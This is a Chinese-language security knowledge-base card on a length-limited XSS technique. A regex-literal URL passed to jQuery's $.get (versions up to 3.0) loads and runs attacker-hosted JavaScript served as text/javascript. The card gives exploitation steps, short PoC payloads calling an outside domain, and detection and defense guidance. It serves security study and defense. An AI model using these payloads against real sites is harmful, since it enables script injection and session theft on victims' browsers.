---
id: web-generic-xss-length-limit-regex-url-jquery-get-content-type
title: '长度受限 XSS：jQuery <= 3.0 下 $.get(/\host/) 按响应 Content-Type: text/javascript 自动执行外部 JS'
type: scenario
domain: web
path: web/generic/xss
technique: length-limit-regex-literal-url-jquery-get-script-exec
affected_versions: jQuery <= 3.0（原文：该漏洞只在 jQuery 3.00 及以前版本有效）
tags:
- xss
- length-limit
- javascript-uri
- jquery
- ajax
- content-type
- regex
- url-parsing
- payload-construction
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1392
  verified_at: '2026-12-19T19:09:45+08:00'
  notes: 已对照原文与截图核对：jQuery 3.00 及以前版本 $.get(url) 按响应 Content-Type text/javascript 自动以 script 执行，原文 POC 用 jquery-2.2.4 验证（img/04），payload javascript:$.get(/\㎠.㎺/) 实测 25 字符（原文标注 23）、明文域版 28 字符；affected_versions 按原文明示“该漏洞只在 jQuery 3.00 及以前版本有效”保留；审阅时澄清一句话结论中原文标注 23 的归属、并将“8 个字符左右”改为 9 字符，已同步草稿。dedup 复跑除自身外与同文 getScript 卡判 likely_duplicate（cos 0.9359，tag 重合 0.7），两卡版本前提、响应头条件与 sink 语义（$.get 对 $.getScript）不同，作为同文变体并列保留，dup-scan.json 无涉及 pair。未实机验证。
url: /docs/web/generic/xss/web-generic-xss-length-limit-regex-url-jquery-get-content-type/
draft: false
kb_aliases:
- $.get(/\host/)
- jQuery get text/javascript 执行
- jQuery 3.0 前 content-type script
- jQuery AJAX 自动推断 script
- 正则字面量作 URL $.get
- 23 字符 XSS
---

## 一句话结论

jQuery 3.0 及以前版本的 `$.get(url)` 会按响应 `Content-Type` 自动推断类型，若攻击者服务器的响应是 `text/javascript`，响应体就会被当脚本全局执行；因此在 `<a href="javascript:...">` 的长度受限注入点只需写 `javascript:$.get(/\㎠.㎺/)`（25 字符，原文标注 23；明文域 `javascript:$.get(/\cm2.pw/)` 为 28 字符），用正则字面量 `/\host/` 经 `RegExp.toString()` + 反斜杠 URL 归一化充当 `//host/`，即可让 jQuery 拉取并执行攻击者域的外部 JS。

## 原理

- **jQuery 1.x/2.x 的 content-type 自动推断**：`$.get(url)` 等价 `jQuery.get(url, data, success, type)`，`type` 留空时 `jQuery.ajax` 以响应头 `Content-Type` 推断 dataType：`text/javascript`（及 `application/javascript` 等 JS MIME）被判为 `script`，响应文本再经全局 eval（`jQuery.globalEval`）执行。攻击者控制服务器，可固定让响应头为 `text/javascript`、响应体为任意 JS。
- **版本边界**：jQuery 3.0 移除了“未指定 dataType 时按响应 content-type 把响应当脚本执行”的逻辑，因此原文明确指出该手法只在 jQuery 3.00 及以前版本有效（PoC 用 jquery-2.2.4 验证）；`$.getScript` 则不受此限。
- **正则字面量 URL 压缩**：参数 `/\cm2.pw/` 被字符串化成 `"/\cm2.pw/"`（`RegExp.prototype.toString()`），URL 解析器把特殊 scheme 的相对 URL 中 `\` 归一化为 `/`，得到协议相对地址 `//cm2.pw/` → `https://cm2.pw/`。正则字面量 `/\cm2.pw/` 9 个字符、不需要引号。
- **域名字符再压缩**：`㎠`（U+33A0 → IDNA `cm2`）、`㎺`（U+33BA → `pw`）是单字符兼容字符，把 6 字符域名压到 3 字符；`javascript:$.get(/\㎠.㎺/)` 实测 25 字符（原文标注 23）。
- **长度对比**：`$.get(` 比 `$.getScript(` 短 6 个字符，是页面有旧版 jQuery 时更短的入口，但多了 Content-Type 与版本两个前提。
- **边界**：页面需已加载 jQuery <= 3.0；响应需 `text/javascript`；CSP 若禁止 `unsafe-eval`（jQuery 用全局 eval 执行响应）则会被拦。

## 触发条件

- 注入点在 `<a href="javascript:...">` 且长度受限（约 25-32 字符以内）。
- 页面已加载 jQuery <= 3.0（3.0 起不再按响应 content-type 自动执行）。
- 攻击者服务器返回 `Content-Type: text/javascript` 的 JS 响应体。
- 页面 CSP 允许 eval；`javascript:` 未被过滤；需受害者点击。

## 利用步骤

1. 确认页面 jQuery 版本（<= 3.0）及注入点长度预算。
2. 在攻击者域名部署 JS，并让服务器返回 `Content-Type: text/javascript`。
3. 生成短 payload：`javascript:$.get(/\㎠.㎺/)`（25 字符）或 `javascript:$.get(/\cm2.pw/)`（28 字符）。
4. 注入 `<a href="javascript:$.get(/\㎠.㎺/)">Click</a>`，诱导受害者点击。
5. `$.get` 取回 `text/javascript` 响应并自动全局执行，完成利用。

## PoC

```html
<!-- 页面已加载 jQuery <= 3.0 时 -->
<a href="javascript:$.get(/\㎠.㎺/)">Click</a>
```

```text
# 原文演示（jQuery 2.2.4）
<script src='https://code.jquery.com/jquery-2.2.4.min.js'></script><a href="javascript:$.get(/\㎠.㎺/)">Click</a>
```

```text
字符数：
javascript:$.get(/\㎠.㎺/)  -> 25
javascript:$.get(/\cm2.pw/) -> 28
```

## 变体与关联

- 不受版本限制的 `$.getScript` 版见 [[web-generic-xss-length-limit-regex-url-jquery-getscript]]；Chromium `import()` 版见 [[web-generic-xss-length-limit-regex-url-import-chromium]]。
- 兼容字符缩短域名细节见 [[web-generic-xss-shortest-payload-script-src-idn-domain]]。
- 若页面无 jQuery，可换 `eval(name)`（见 [[web-generic-xss-length-limit-href-js-uri-eval-name]]）。
- jQuery 3.x 下该 content-type 自动执行已移除，同一 payload 需换 `$.getScript` 或 `import()`。

## 检测与防御

- **协议白名单**：href 等 URL 属性拒绝 `javascript:`；短输入同样拦截 `javascript:`、`$.get(` 等特征。
- **升级 jQuery**：升至 3.0+ 可消除未指定 dataType 时按 `text/javascript` 响应自动执行的行为（但仍应修 XSS 注入点本身）。
- **CSP**：禁止 `unsafe-eval` 可阻断 jQuery 的全局 eval 执行路径；`script-src` 白名单限制外域。
- **检测**：请求参数中出现 `javascript:$.get(`、`javascript:` 后跟 `/\` 正则特征；服务端审计 jQuery 版本。

